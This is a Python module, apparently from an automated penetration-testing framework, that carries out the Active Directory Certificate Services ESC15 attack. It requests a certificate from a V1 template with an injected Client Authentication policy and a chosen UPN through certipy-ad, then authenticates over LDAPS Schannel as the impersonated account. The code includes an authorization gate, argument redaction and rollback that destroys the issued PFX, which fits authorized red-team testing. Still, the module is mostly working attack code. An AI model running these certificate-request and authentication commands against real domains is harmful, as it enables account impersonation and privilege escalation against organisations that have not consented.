"""ESC15 V1 template Client Authentication policy injection with Schannel proof."""
from __future__ import annotations

from dataclasses import replace
from pathlib import Path

from cryptography.hazmat.primitives.serialization import pkcs12
from cryptography.x509 import ExtensionNotFound, ObjectIdentifier

from .. import proof
from ..recommend import values
from ._rollback_common import key_material_obligation
from .adcs_esc1 import ADCSESC1Executor, _RE_REQ_ISSUED
from .adcs_esc10 import _SAN_UPN, _SCHANNEL_ID
from .base import StepRecord, redact_argv


CLIENT_AUTH_OID = "1.3.6.1.5.5.7.3.2"
_APP_POLICIES_EXTENSION = ObjectIdentifier("1.3.6.1.4.1.311.21.10")
_CLIENT_AUTH_OID_DER = bytes.fromhex("2b06010505070302")


class ADCSESC15ClientAuthExecutor(ADCSESC1Executor):
    technique = "ADCS-ESC15-CLIENT-AUTH"
    recovers_credentials = False
    verified_recipe = True
    recipe_ref = ("ESC15 V1 template request with Client Authentication application "
                  "policy and selected UPN; verify issued policy, authenticate via "
                  "LDAPS Schannel as the selected account, destroy issued PFX")

    def param_specs(self, ctx, finding):
        specs = super().param_specs(ctx, finding)
        result = []
        for spec in specs:
            if spec.name == "target_host":
                continue
            if spec.name == "template":
                spec = replace(spec,
                               recommended=(finding.entity or {}).get("template"),
                               description="Enrollable V1 template with subject supply enabled.")
            elif spec.name == "impersonate":
                spec = replace(spec, description="Account UPN to request and verify over LDAPS Schannel.")
            result.append(spec)
        return result

    @staticmethod
    def _upn(principal, domain):
        if "\\" in principal:
            principal = principal.rsplit("\\", 1)[1]
        return principal if "@" in principal else f"{principal}@{domain}"

    @staticmethod
    def _sam(principal):
        return principal.rsplit("\\", 1)[-1].split("@", 1)[0]

    @staticmethod
    def _has_client_auth_policy(pfx):
        try:
            _, cert, _ = pkcs12.load_key_and_certificates(Path(pfx).read_bytes(), None)
            extension = cert.extensions.get_extension_for_oid(_APP_POLICIES_EXTENSION)
            return _CLIENT_AUTH_OID_DER in extension.value.value
        except (AttributeError, ExtensionNotFound, OSError, TypeError, ValueError):
            return False

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        upn = self._upn(v["impersonate"], ctx.config.domain)
        scheme = f" -ldap-scheme {v['ldap_scheme']}" if v.get("ldap_scheme") else ""
        return [
            f"certipy-ad req -ca {v['ca']} -template {v['template']} "
            f"-upn {upn} -application-policies {CLIENT_AUTH_OID} "
            f"-target {v['ca_host']}{scheme}",
            "inspect issued PFX for Client Authentication application policy",
            "certipy-ad auth -pfx *** -ldap-shell -ldap-scheme ldaps "
            "(verify Schannel maps to selected account)",
            "ROLLBACK: destroy issued PFX and verify file absence",
        ]

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def finish(terminal=None, complete=False):
            return self._artifact(steps, gate, mutation, terminal, complete, errors)

        def record(name, argv, result, ok):
            steps.append(StepRecord(name, ok, redact_argv(argv), result.returncode))

        upn = self._upn(v["impersonate"], cfg.domain)
        verdict = ctx.authorizer.authorize(
            "adcs_cert_request", {"ca": v["ca"], "template": v["template"], "upn": upn})
        if verdict == "denied":
            gate.update(classifier="denied", op="adcs_cert_request")
            errors.append("gate_denied:adcs_cert_request")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="adcs_cert_request")

        argv = ["certipy-ad", "req", *self._op_auth_argv(cfg), "-dc-ip", cfg.dc_ip,
                "-ca", v["ca"], "-template", v["template"], "-upn", upn,
                "-application-policies", CLIENT_AUTH_OID, "-target", v["ca_host"]]
        if v.get("ldap_scheme"):
            argv += ["-ldap-scheme", v["ldap_scheme"]]
        ctx._pending_teardown = key_material_obligation(out_dir, ca=v["ca"], serial=None)
        result = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        output = (result.stdout or "") + (result.stderr or "")
        issued = result.returncode == 0 and bool(_RE_REQ_ISSUED.search(output))
        pfx = self._parse_pfx(output, out_dir, v["impersonate"])
        serial = self._parse_serial(output)
        ctx._pending_teardown.update(pfx=pfx, serial=serial)
        record("cert_request", argv, result, issued)
        if not issued:
            errors.append("cert_request_failed")
            return finish()
        mutation["applied"] = True

        policy_ok = self._has_client_auth_policy(pfx)
        steps.append(StepRecord("client_auth_policy_check", policy_ok, [], None))
        if not policy_ok:
            errors.append("client_auth_policy_absent")
            self._rollback(ctx, v["ca"], serial, mutation, steps, errors, pfx, None)
            return finish()

        argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", cfg.dc_ip,
                "-ldap-shell", "-ldap-scheme", "ldaps"]
        result = ctx.runner.run(argv, timeout=cfg.tool_timeout_s,
                                cwd=str(out_dir), input_data="exit\n")
        output = (result.stdout or "") + (result.stderr or "")
        san = _SAN_UPN.search(output)
        bound = _SCHANNEL_ID.search(output)
        bound_sam = self._sam(bound.group(1)) if bound else ""
        auth_ok = (result.returncode == 0 and san is not None and bound is not None
                   and san.group(1).casefold() == upn.casefold()
                   and bound_sam.casefold() == self._sam(v["impersonate"]).casefold())
        record("schannel_auth", argv, result, auth_ok)
        if not auth_ok:
            errors.append("schannel_mapping_not_proved")

        terminal = proof.build_terminal_fact(
            self.terminal_kind, ok=auth_ok, impersonated=v["impersonate"],
            predicate=(f"issued a {v['template']} certificate from {v['ca']} with "
                       f"Client Authentication application policy and mapped over "
                       f"LDAPS Schannel to {upn}"),
            proof_token=proof.proof_token(self.technique, cfg.domain, v["ca"],
                                          v["template"], upn, "schannel"),
            extra={"ca": v["ca"], "template": v["template"], "ca_host": v["ca_host"]})
        self._rollback(ctx, v["ca"], serial, mutation, steps, errors, pfx, None)
        if serial:
            errors.append(f"advisory:ca_db_revocation_followup:serial={serial}")
        return finish(terminal, bool(auth_ok and mutation["rollback"]["verified"]))
